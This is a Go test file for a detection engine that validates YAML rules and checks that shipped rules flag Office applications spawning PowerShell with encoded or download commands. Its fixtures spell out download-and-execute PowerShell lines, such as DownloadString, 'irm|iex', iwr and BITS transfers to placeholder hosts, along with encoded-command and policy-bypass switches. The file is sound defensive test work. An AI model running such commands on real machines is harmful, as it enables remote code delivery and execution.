package detection

import (
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

const validRule = `name: Valid
id: SENT-TEST-001
severity: low
match:
  event_type: process_start
conditions:
  - process.command_line|contains: value
`

func TestLoadRulesRejectsInvalidRules(t *testing.T) {
	cases := map[string]struct {
		rule string
		want string
	}{
		"unknown top-level key":         {validRule + "condition: typo\n", "condition"},
		"unknown severity":              {strings.Replace(validRule, "low", "spicy", 1), "severity"},
		"numeric match value":           {strings.Replace(validRule, "event_type: process_start", "event_type: 7", 1), "event_type"},
		"empty match list":              {strings.Replace(validRule, "event_type: process_start", "event_type: []", 1), "event_type"},
		"empty condition value":         {strings.Replace(validRule, "contains: value", `contains: ""`, 1), "non-empty"},
		"mixed condition values":        {strings.Replace(validRule, "contains: value", `contains: [value, 7]`, 1), "non-empty"},
		"nested condition list":         {strings.Replace(validRule, "contains: value", `contains: [[value]]`, 1), "non-empty"},
		"phrase in contains_word":       {strings.Replace(validRule, "contains: value", `contains_word: "two words"`, 1), "contains_word"},
		"unknown PowerShell parameter":  {strings.Replace(validRule, "contains: value", "powershell_parameter: EncodedComand", 1), "EncodedComand"},
		"abbreviated rule parameter":    {strings.Replace(validRule, "contains: value", "powershell_parameter: ec", 1), "ec"},
		"parameter on a name field":     {strings.Replace(validRule, "process.command_line|contains: value", "process.name|powershell_parameter: EncodedCommand", 1), "process.command_line"},
		"empty any":                     {strings.Replace(validRule, "process.command_line|contains: value", "any: []", 1), "any"},
		"any without a list":            {strings.Replace(validRule, "process.command_line|contains: value", "any: value", 1), "any"},
		"nested any":                    {strings.Replace(validRule, "process.command_line|contains: value", "any: [{any: [{process.name|contains: x}]}]", 1), "any"},
		"bad operator inside any":       {strings.Replace(validRule, "process.command_line|contains: value", "any: [{process.name|matches: x}]", 1), "operators"},
		"same field in both notations":  {strings.Replace(validRule, "  event_type: process_start", "  process.name: a.exe\n  process:\n    name: b.exe", 1), "process.name"},
		"second document in one file":   {validRule + "---\n" + validRule, "one rule"},
		"condition with two operators":  {strings.Replace(validRule, "contains: value", "contains: value\n    process.name|contains: x", 1), "exactly one"},
		"condition value missing":       {strings.Replace(validRule, "contains: value", "contains:", 1), "non-empty"},
		"whitespace-only rule identity": {strings.Replace(validRule, "SENT-TEST-001", `"  "`, 1), "id"},
	}
	for name, test := range cases {
		t.Run(name, func(t *testing.T) {
			_, err := LoadRules(ruleDirectory(t, map[string]string{"rule.yaml": test.rule}))
			if err == nil || !strings.Contains(err.Error(), test.want) {
				t.Fatalf("LoadRules() error = %v, want it to mention %q", err, test.want)
			}
		})
	}
}

func TestLoadRulesRejectsDuplicateIDs(t *testing.T) {
	for name, second := range map[string]string{
		"identical ID":              validRule,
		"ID differing only by case": strings.Replace(validRule, "SENT-TEST-001", "sent-test-001", 1),
	} {
		t.Run(name, func(t *testing.T) {
			_, err := LoadRules(ruleDirectory(t, map[string]string{"a.yaml": validRule, "b.yml": second}))
			if err == nil || !strings.Contains(err.Error(), "duplicate rule ID") || !strings.Contains(err.Error(), "a.yaml") || !strings.Contains(err.Error(), "b.yml") {
				t.Fatalf("LoadRules() error = %v, want duplicate rule ID naming both files", err)
			}
		})
	}
}

func TestLoadRulesReadsBothYAMLExtensions(t *testing.T) {
	rules, err := LoadRules(ruleDirectory(t, map[string]string{
		"b.yaml": validRule,
		"a.yml":  strings.Replace(validRule, "SENT-TEST-001", "SENT-TEST-002", 1),
	}))
	if err != nil {
		t.Fatal(err)
	}
	if len(rules) != 2 || rules[0].ID != "SENT-TEST-002" || rules[1].ID != "SENT-TEST-001" {
		t.Fatalf("rules = %#v", rules)
	}
}

func TestShippedRulesDetectSuspiciousOfficePowerShell(t *testing.T) {
	cases := []struct {
		name, parent, process, commandLine string
		want                               []string
	}{
		{"original encoded command", "WINWORD.EXE", "powershell.exe", "powershell.exe -EncodedCommand AAA=", []string{"SENT-EXEC-001"}},
		{"original download string", "EXCEL.EXE", "powershell.exe", `powershell.exe -c "(New-Object Net.WebClient).DownloadString('http://x')"`, []string{"SENT-EXEC-001"}},
		{"nested encoded command", "OUTLOOK.EXE", "powershell.exe", `powershell.exe -NoProfile -Command "powershell -enc AAA="`, []string{"SENT-EXEC-001"}},
		{"shortest spelling", "winword.exe", "PowerShell.exe", "powershell -e AAA=", []string{"SENT-EXEC-001"}},
		{"ec alias in pwsh", "POWERPNT.EXE", "pwsh.exe", `"C:\Program Files\PowerShell\7\pwsh.exe" -nop -w hidden -ec AAA=`, []string{"SENT-EXEC-001"}},
		{"unquoted path containing spaces", "POWERPNT.EXE", "pwsh.exe", `C:\Program Files\PowerShell\7\pwsh.exe -NoLogo -en AAA=`, []string{"SENT-EXEC-001"}},
		{"policy bypass before short form", "MSACCESS.EXE", "powershell.exe", "powershell -ep bypass -version 2 -WindowStyle Hidden -E AAA=", []string{"SENT-EXEC-001"}},
		{"slash prefix", "ONENOTE.EXE", "powershell.exe", "powershell /ENC AAA=", []string{"SENT-EXEC-001"}},
		{"en dash prefix", "MSPUB.EXE", "powershell.exe", "powershell \u2013enc AAA=", []string{"SENT-EXEC-001"}},
		{"double dash prefix", "VISIO.EXE", "pwsh.exe", "pwsh --e AAA=", []string{"SENT-EXEC-001"}},
		{"quoted switch", "WINWORD.EXE", "powershell.exe", `powershell "-e" AAA=`, []string{"SENT-EXEC-001"}},
		{"web request alias", "WINWORD.EXE", "powershell.exe", `powershell -c "iwr http://x -OutFile y"`, []string{"SENT-EXEC-002"}},
		{"alias after pipe", "EXCEL.EXE", "pwsh.exe", `pwsh -c "'http://x'|irm|iex"`, []string{"SENT-EXEC-002"}},
		{"download file method", "POWERPNT.EXE", "powershell.exe", `powershell -c "$c.DownloadFile('http://x','y')"`, []string{"SENT-EXEC-002"}},
		{"BITS transfer", "OUTLOOK.EXE", "powershell.exe", "powershell Start-BitsTransfer http://x y", []string{"SENT-EXEC-002"}},
		{"curl executable", "WINWORD.EXE", "powershell.exe", "powershell -c curl.exe -o y http://x", []string{"SENT-EXEC-002"}},
		{"both behaviours", "WINWORD.EXE", "powershell.exe", `powershell -c "iwr http://x -OutFile y; $c.DownloadString('http://z')"`, []string{"SENT-EXEC-001", "SENT-EXEC-002"}},

		{"execution policy", "WINWORD.EXE", "powershell.exe", `powershell.exe -ExecutionPolicy Bypass -File C:\t\report.ps1`, nil},
		{"abbreviated execution policy", "WINWORD.EXE", "powershell.exe", "powershell.exe -ex bypass -File report.ps1", nil},
		{"error action in a command", "WINWORD.EXE", "powershell.exe", `powershell.exe -Command "Get-Item x -ErrorAction Stop"`, nil},
		{"encoding option in a command", "OUTLOOK.EXE", "powershell.exe", `powershell.exe -NoProfile -Command "Get-Content a -Encoding utf8"`, nil},
		{"dash e inside a command", "EXCEL.EXE", "powershell.exe", `powershell.exe -NoProfile -Command git commit -e`, nil},
		{"dash e as a script argument", "EXCEL.EXE", "powershell.exe", "powershell.exe -File build.ps1 -e production", nil},
		{"dash e as an option value", "EXCEL.EXE", "powershell.exe", "powershell.exe -WorkingDirectory -e -File build.ps1", nil},
		{"implicit command", "EXCEL.EXE", "powershell.exe", "powershell.exe build.ps1 -e production", nil},
		{"exit switch", "EXCEL.EXE", "powershell.exe", "powershell.exe -NoExit -NonInteractive", nil},
		{"confirm contains irm", "EXCEL.EXE", "powershell.exe", `powershell.exe -c "Remove-Item x -Confirm:$false"`, nil},
		{"curl inside another word", "EXCEL.EXE", "powershell.exe", `powershell.exe -c "Show-Curling; my-curl; curl_notes"`, nil},
		{"empty command line", "EXCEL.EXE", "powershell.exe", "", nil},
		{"non-Office parent", "explorer.exe", "powershell.exe", "powershell.exe -enc AAA=", nil},
		{"non-PowerShell child", "WINWORD.EXE", "cmd.exe", "cmd.exe -enc AAA=", nil},
	}
	rules, err := LoadRules("rules")
	if err != nil {
		t.Fatal(err)
	}
	engine := NewEngine(rules)
	for _, test := range cases {
		t.Run(test.name, func(t *testing.T) {
			var got []string
			for _, detection := range engine.Evaluate([]Event{processStart(test.parent, test.process, test.commandLine)}) {
				got = append(got, detection.RuleID)
			}
			if !reflect.DeepEqual(got, test.want) {
				t.Fatalf("rules for %q = %v, want %v", test.commandLine, got, test.want)
			}
		})
	}
}

func TestMatchedConditionsNameOnlyTheValuesThatMatched(t *testing.T) {
	rules, err := LoadRules("rules")
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		event  Event
		ruleID string
		name   string
		want   []string
	}{
		{processStart("excel.exe", "POWERSHELL.EXE", "powershell -enc AAA="), "SENT-EXEC-001", "Office Spawns Suspicious PowerShell", []string{
			"event_type=process_start",
			"parent.name=EXCEL.EXE",
			"process.name=powershell.exe",
			"process.command_line|contains_word=-enc",
			`process.command_line|powershell_parameter=EncodedCommand (written as "-enc")`,
		}},
		{processStart("POWERPNT.EXE", "pwsh.exe", "pwsh -nop -ec AAA="), "SENT-EXEC-001", "Office Spawns Suspicious PowerShell", []string{
			"event_type=process_start",
			"parent.name=POWERPNT.EXE",
			"process.name=pwsh.exe",
			`process.command_line|powershell_parameter=EncodedCommand (written as "-ec")`,
		}},
		{processStart("WINWORD.EXE", "powershell.exe", "powershell iwr http://x; irm http://y"), "SENT-EXEC-002", "Office Spawns PowerShell Download Command", []string{
			"event_type=process_start",
			"parent.name=WINWORD.EXE",
			"process.name=powershell.exe",
			"process.command_line|contains_word=iwr,irm",
		}},
	}
	for _, test := range cases {
		for range 50 {
			results := NewEngine(rules).Evaluate([]Event{test.event})
			if len(results) != 1 || results[0].RuleID != test.ruleID || results[0].RuleName != test.name {
				t.Fatalf("results = %#v", results)
			}
			if !reflect.DeepEqual(results[0].MatchedConditions, test.want) {
				t.Fatalf("matched conditions = %#v, want %#v", results[0].MatchedConditions, test.want)
			}
		}
	}
}

func processStart(parent, process, commandLine string) Event {
	return Event{EventID: "evt", EventType: "process_start", Process: Process{Name: process, CommandLine: commandLine}, Parent: Process{Name: parent}}
}

func ruleDirectory(t *testing.T, files map[string]string) string {
	t.Helper()
	dir := t.TempDir()
	for name, content := range files {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}
